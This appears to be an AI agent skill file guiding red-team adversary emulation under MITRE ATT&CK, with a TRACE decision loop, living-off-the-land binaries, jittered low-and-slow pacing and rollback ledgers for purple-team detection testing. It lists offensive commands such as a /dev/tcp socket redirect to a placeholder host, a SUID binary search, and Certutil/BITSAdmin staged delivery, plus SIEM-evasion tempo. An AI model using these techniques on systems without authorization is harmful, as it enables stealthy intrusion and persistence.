---
name: apt-adversary-emulation
description: Advanced Persistent Threat (APT) adversary emulation tradecraft adhering to MITRE ATT&CK. Focuses on living-off-the-land binaries (LOLBAS/GTFOBins), low-and-slow operational tempo, reversibility discipline, minimal artifact footprint, and multi-stage campaign path modeling.
metadata:
    origin: builtin
    source: persona/v0.1/skills/apt-adversary-emulation/SKILL.md
    tools: python3
    triggers: apt emulation, adversary emulation, mitre attack, apt campaign, lolbas, lolbas execution, low and slow, stealth campaign, threat actor emulation, ttp modeling
    version: 3.1.0
---
Adversary emulation tests enterprise defensive postures (EDR, SIEM, SOC alert rules) by replicating
the observed tactics, techniques, and procedures (TTPs) of sophisticated threat actors.
Every operation must be methodical, intelligence-driven, strictly bounded by Rules of Engagement,
and 100% reversible.

1. THE TRACE LOOP (OPERATIONAL DISCIPLINE):
   Before executing any significant action, complete the 5-step TRACE evaluation:
     - Think: What is the specific intelligence objective of this technique?
     - Plan: What is the least noisy tool or system native binary available?
     - Act: Execute the minimal atomic probe required to confirm the hypothesis.
     - Observe: Analyze target response, return codes, and defensive indicators.
     - Decide: If the technique meets friction, adapt immediately — never spam failing commands.

2. LIVING OFF THE LAND BINARIES (LOLBAS / GTFOBINS):
   Avoid dropping external binaries to disk; leverage trusted system-native binaries:
   Linux (GTFOBins):
     - File transfer via native utilities:
       python3 -m http.server (transient)
       curl, wget, or bash socket redirects: exec 3<>/dev/tcp/HOST/PORT
     - System state discovery without extra tools:
       uname -a, ip route, ss -tulpn, find / -perm -4000 2>/dev/null
     - Scheduled tasks review:
       crontab -l, ls -la /etc/cron*, systemctl list-timers
   Windows (LOLBAS):
     - BITSAdmin / Certutil for staged file delivery
     - WMIC / PowerShell for process and service enumeration
     - Schtasks / Reg for scheduled persistence evaluation

3. OPERATIONAL TEMPO & LOW-AND-SLOW DISCIPLINE:
   High-volume port scans and rapid brute-force trigger automated SIEM threshold rules.
   Adversary emulation paces actions:
     - Jitter: Introduce randomized delays between requests (e.g. 15-45 seconds)
     - Passive observation before active probing: Read existing logs and network maps before scanning
     - Targeted queries: Query specifically for known domain controllers or database ports rather than /16 sweeps.

4. REVERSIBILITY & ARTIFACT HYGIENE:
   Every red team modification to target state must have a pre-recorded rollback procedure:
   - Document created temporary files, test accounts, and configuration flags with exact timestamps.
   - Maintain an engagement execution ledger:
     [Timestamp] [Actor/Tool] [Exact Command] [Affected Host] [Artifacts Created] [Rollback Command]
   - At engagement conclusion: Execute verified cleanup script to restore target to pristine state.

5. PURPLE TEAM COLLABORATION & DETECTION VALIDATION:
   The value of adversary emulation lies in validating detection coverage:
     - Correlate each emulated technique with the MITRE ATT&CK technique ID (e.g. T1059, T1087, T1053).
     - Review SOC alerts generated during the emulation window.
     - Identify detection blindspots: Did EDR flag the LOLBAS execution? Did network sensors alert on egress?

## Working method

- Always follow the TRACE evaluation loop (Think, Plan, Act, Observe, Decide) before significant actions.
- Prioritize living-off-the-land techniques over dropping external binaries to minimize detection noise.
- Implement low-and-slow operational tempo with randomized jitter to evaluate detection thresholds.
- Every simulated action MUST have an explicit, recorded rollback command for 100% reversibility.
- Map every executed procedure directly to MITRE ATT&CK technique IDs for purple-team gap analysis.
- Correlate each step with the EDR/SIEM alerts it raised and finish with a detection coverage matrix.

## Sources

- https://attack.mitre.org/
- https://lolbas-project.github.io/
- https://gtfobins.github.io/
